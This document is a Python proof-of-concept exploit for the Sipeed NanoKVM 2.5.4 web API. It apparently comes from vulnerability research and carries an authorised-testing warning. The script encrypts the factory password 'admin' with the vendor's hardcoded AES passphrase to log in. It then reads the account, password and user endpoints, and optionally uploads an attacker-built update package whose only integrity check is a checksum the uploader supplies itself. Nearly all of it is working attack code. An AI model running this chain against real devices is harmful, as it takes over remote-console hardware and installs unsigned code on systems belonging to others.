#!/usr/bin/env python3
"""Sipeed NanoKVM 2.5.4 (B12-24) - default credential -> unsigned offline update chain PoC.

Python standard library only; `openssl` (CLI) is used to build the password
ciphertext exactly the way the vendor web UI does it
(web/assets/encrypt-DZrGFrb4.js):
    AES.encrypt(password, "nanokvm-sipeed-2024").toString()   (OpenSSL "Salted__" format,
                                     AES-256-CBC, EVP_BytesToKey with MD5), then encodeURIComponent()
and the vendor server decrypts it with utils.DecodeDecrypt (utils/encrypt.go:22) ->
aes256.Decrypt(cipher, "nanokvm-sipeed-2024").

Steps (each request is printed verbatim):
  1. control  : GET  /api/auth/account without a session            -> 401 unauthorized
  2. control  : POST /api/auth/login with a wrong password          -> code -2
  3. PoC      : POST /api/auth/login admin / admin                  -> code 0 + nano-kvm-token cookie
  4. PoC      : GET  /api/auth/account, /api/auth/password, /api/auth/users with that session
  5. optional : POST /api/application/update/offline with an attacker-built package whose only
                integrity value is the SHA-256 the uploader puts in X-SHA256-Checksum.
                First with a wrong checksum (control, rejected), then with the self-computed one.

Only run this against a device/VM you are authorised to test (e.g. the QEMU guest built from the
firmware image).  Never run it against a production NanoKVM.
"""
import argparse
import hashlib
import http.client
import json
import os
import secrets
import subprocess
import sys
import urllib.parse

PASSPHRASE = "nanokvm-sipeed-2024"   # web/assets/encrypt-DZrGFrb4.js: Jt=`nanokvm-sipeed-2024`


def vendor_encrypt(password: str) -> str:
    """AES-256-CBC, EVP_BytesToKey(MD5), 'Salted__' + salt + ct, base64, percent-encoded."""
    ct = subprocess.run(
        ["openssl", "enc", "-aes-256-cbc", "-md", "md5", "-pass", "pass:" + PASSPHRASE, "-a", "-A"],
        input=password.encode(), capture_output=True, check=True).stdout.decode().strip()
    return urllib.parse.quote(ct, safe="")


class Client:
    def __init__(self, target: str):
        u = urllib.parse.urlsplit(target)
        self.host, self.port = u.hostname, u.port or 80
        self.cookie = None

    def request(self, method: str, path: str, body: bytes = b"", headers=None, timeout=600):
        h = {"Host": f"{self.host}:{self.port}", "Connection": "close"}
        if self.cookie:
            h["Cookie"] = self.cookie
        if headers:
            h.update(headers)
        c = http.client.HTTPConnection(self.host, self.port, timeout=timeout)
        c.request(method, path, body=body, headers=h)
        r = c.getresponse()
        data = r.read()
        setc = r.getheader("Set-Cookie")
        c.close()
        return r.status, dict(r.getheaders()), data, setc

    def show(self, title, status, data):
        body = data.decode("utf-8", "replace").strip()
        print(f"$ {title}\n< HTTP {status}\n< {body}\n")
        return body


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://127.0.0.1:46324")
    ap.add_argument("--password", default="admin", help="web password to try (default: factory 'admin')")
    ap.add_argument("--package", help="tar.gz to upload in step 5 (built by build_poc_package.sh)")
    ap.add_argument("--skip-upload", action="store_true")
    a = ap.parse_args()
    c = Client(a.target)
    js = {"Content-Type": "application/json"}

    print(f"target {a.target}")
    # 1. control: no session
    s, _, d, _ = c.request("GET", "/api/auth/account")
    c.show("GET /api/auth/account            (control: no session)", s, d)

    # 2. control: wrong password, properly encrypted with the vendor scheme
    bad = json.dumps({"username": "admin", "password": vendor_encrypt(secrets.token_urlsafe(12))}).encode()
    s, _, d, _ = c.request("POST", "/api/auth/login", bad, js)
    c.show("POST /api/auth/login admin / <random wrong password>   (control)", s, d)

    # 3. PoC: factory default credential
    enc = vendor_encrypt(a.password)
    body = json.dumps({"username": "admin", "password": enc}).encode()
    s, _, d, setc = c.request("POST", "/api/auth/login", body, js)
    print(f"$ POST /api/auth/login {{\"username\":\"admin\",\"password\":\"{enc}\"}}   (password = {a.password!r}, "
          f"AES-256-CBC key {PASSPHRASE!r}, URL-encoded)")
    b = d.decode("utf-8", "replace").strip()
    print(f"< HTTP {s}\n< Set-Cookie: {setc}\n< {b}\n")
    if setc and "nano-kvm-token=" in setc:
        c.cookie = setc.split(";", 1)[0]
        print(f"[+] default credential admin/{a.password} accepted, session cookie {c.cookie[:60]}...\n")
    else:
        print("[-] login failed")
        return 1

    # 4. PoC: what the default session can reach
    for p in ("/api/auth/account", "/api/auth/password", "/api/auth/users"):
        s, _, d, _ = c.request("GET", p)
        c.show(f"GET {p}" + " " * (26 - len(p)) + f"(Cookie: nano-kvm-token=..., session of admin/{a.password})", s, d)

    # 5. optional: unsigned offline update
    if a.package and not a.skip_upload:
        blob = open(a.package, "rb").read()
        real = hashlib.sha256(blob).hexdigest()
        name = os.path.basename(a.package)

        def upload(sha, tag):
            bnd = "----poc" + secrets.token_hex(8)
            part = (f"--{bnd}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"{name}\"\r\n"
                    f"Content-Type: application/gzip\r\n\r\n").encode() + blob + f"\r\n--{bnd}--\r\n".encode()
            hd = {"Content-Type": f"multipart/form-data; boundary={bnd}", "X-SHA256-Checksum": sha}
            s, _, d, _ = c.request("POST", "/api/application/update/offline", part, hd)
            c.show(f"POST /api/application/update/offline  file={name} ({len(blob)} bytes)  X-SHA256-Checksum: {sha}   {tag}", s, d)

        upload("0" * 64, "(control: wrong value)")
        upload(real, "(sha256 computed by the uploader: sha256sum " + name + ")")
    return 0


if __name__ == "__main__":
    sys.exit(main())
